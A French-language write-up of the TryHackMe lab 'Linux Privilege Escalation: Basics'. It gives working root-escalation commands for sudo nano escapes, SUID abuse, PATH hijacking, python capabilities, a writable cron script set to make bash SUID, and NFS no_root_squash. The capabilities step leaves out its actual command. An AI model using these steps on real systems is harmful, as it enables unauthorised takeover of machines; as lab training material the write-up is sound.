# Write-up – TryHackMe: Linux Privilege Escalation: Basics

**Room :** [Linux Privilege Escalation: Basics](https://tryhackme.com/room/linprivbasics)

Cette room a pour objectif de mettre en pratique les principaux vecteurs d'élévation de privilèges Linux après la phase d'énumération. Chaque tâche utilise une machine différente et se concentre sur une technique spécifique : Sudo, SUID, PATH Hijacking, Capabilities, Cron Jobs et NFS.

---

## Objectifs

* Comprendre les principaux vecteurs de Privilege Escalation Linux.
* Identifier les mauvaises configurations.
* Exploiter ces faiblesses pour obtenir un shell root.
* Développer une méthodologie reproductible.

---

## 1. Exploitation Sudo

## Énumération

Toujours commencer par :

```bash
sudo -l
```

Exemple rencontré :

```text
User john may run the following commands:
(ALL) NOPASSWD: /usr/bin/nano
(ALL) NOPASSWD: /usr/sbin/apache2
```

## Exploitation via Nano

Nano étant exécutable avec les privilèges root :

```bash
sudo nano
```

Puis :

```text
Ctrl+R
Ctrl+X
```

Exécuter :

```bash
reset; sh 1>&0 2>&0
```

Shell root obtenu.

---

## 2. Exploitation SUID

## Recherche des binaires SUID

```bash
find / -perm -4000 -type f 2>/dev/null
```

Les binaires SUID s'exécutent avec les privilèges de leur propriétaire. Lorsqu'un binaire root possède le bit SUID, une mauvaise implémentation peut conduire à une élévation de privilèges.

Exemple :

```text
-rwsr-xr-x root root nano
```

## Exploitation

Lecture de fichiers sensibles :

```bash
nano /etc/shadow
```

ou modification de :

```bash
/etc/passwd
```

afin d'ajouter un utilisateur root.

---

## 3. PATH Hijacking

## Principe

Un programme SUID exécute une commande sans chemin absolu :

```c
system("whoami");
```

ou

```c
system("thm");
```

Le système recherche alors l'exécutable dans les répertoires définis dans :

```bash
echo $PATH
```

## Identification

Analyse du binaire :

```bash
strings /opt/path/mywhoami
```

Résultat :

```text
setuid
setgid
system
whoami
```

Le programme exécute :

```c
system("whoami");
```

sans chemin absolu.

## Exploitation PATH

Ajout de `/tmp` au PATH :

```bash
export PATH=/tmp:$PATH
```

Création d'un faux `whoami` :

```bash
echo "/bin/bash -p" > /tmp/whoami
chmod +x /tmp/whoami
```

Exécution du binaire SUID :

```bash
/opt/path/mywhoami
```

Obtention d'un shell root.

Le détournement du PATH est un classique des CTF et pentests lorsque des programmes privilégiés invoquent des commandes sans chemin absolu.

---

## 4. Linux Capabilities

## Énumération

```bash
getcap -r / 2>/dev/null
```

Résultat :

```text
/usr/bin/python3.12 cap_setuid=ep
```

## Exploitation CAPS

Le capability :

```text
cap_setuid
```

permet à Python de modifier son UID effectif.

Commande :

```bash
whoami
root
```

Les Capabilities permettent d'accorder des privilèges spécifiques sans donner l'ensemble des droits root. Une mauvaise configuration peut toutefois conduire à une élévation complète de privilèges.

---

## 5. Cron Jobs

## Énumération

```bash
cat /etc/crontab
```

Inspection complémentaire :

```bash
ls -al /etc/cron.d/
```

Découverte :

```text
/etc/cron.d/cleanup
```

Contenu :

```text
* * * * * root /usr/local/bin/cleanup.sh
```

## Analyse

```bash
ls -l /usr/local/bin/cleanup.sh
```

Résultat :

```text
-rwxrwxrwx
```

Le script est modifiable par tous.

Contenu :

```bash
#!/bin/bash

find /tmp -type f -mtime +1 -delete
find /var/tmp -type f -mtime +7 -delete
echo "[cleanup] done at $(date)"
```

## Exploitation CRON

Remplacement par :

```bash
#!/bin/bash
chmod u+s /bin/bash
```

Attente de l'exécution du cron.

Puis :

```bash
/bin/bash -p
```

Shell root obtenu.

Les tâches Cron exécutées en tant que root et appelant des scripts modifiables constituent l'un des vecteurs les plus fréquents de PrivEsc Linux.

---

## 6. NFS (No Root Squash)

## Énumération

```bash
cat /etc/exports
```

Résultat :

```text
/opt/nfs *(rw,sync,no_root_squash,no_subtree_check)
```

L'option critique est :

```text
no_root_squash
```

Cette option conserve l'identité root du client NFS.

## Depuis l'AttackBox

Lister les exports :

```bash
showmount -e <TARGET_IP>
```

Montage :

```bash
mkdir /tmp/nfs

mount -t nfs -o vers=3 \
<TARGET_IP>:/opt/nfs \
/tmp/nfs
```

## Création du binaire SUID

```bash
cp /bin/bash /tmp/nfs/bash
chmod +s /tmp/nfs/bash
```

## Sur la cible

```bash
/opt/nfs/bash -p
```

Résultat :

```bash
whoami
root
```

---

## Méthodologie retenue

À chaque accès initial :

```bash
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab
ls -al /etc/cron*
cat /etc/exports
```

Puis rechercher :

1. Ce qui peut être exécuté comme root.
2. Les binaires SUID inhabituels.
3. Les Capabilities dangereuses.
4. Les Cron Jobs exécutés en root.
5. Les détournements possibles du PATH.
6. Les partages NFS avec `no_root_squash`. ([Reddit][3])

## Conclusion

Cette room constitue une excellente introduction pratique aux techniques fondamentales d'élévation de privilèges Linux. Elle met en évidence que la majorité des compromissions root ne reposent pas sur des vulnérabilités complexes mais sur des erreurs de configuration : droits sudo excessifs, binaires SUID mal conçus, Capabilities dangereuses, tâches Cron modifiables ou exports NFS mal configurés.

https://tryhackme.com/room/linprivbasics "TryHackMe | Linux Privilege Escalation: Basics"  
https://www.reddit.com/r/tryhackme/comments/1rtsnsc/the_mental_model_for_linux_privesc/ "The mental model for Linux privesc"
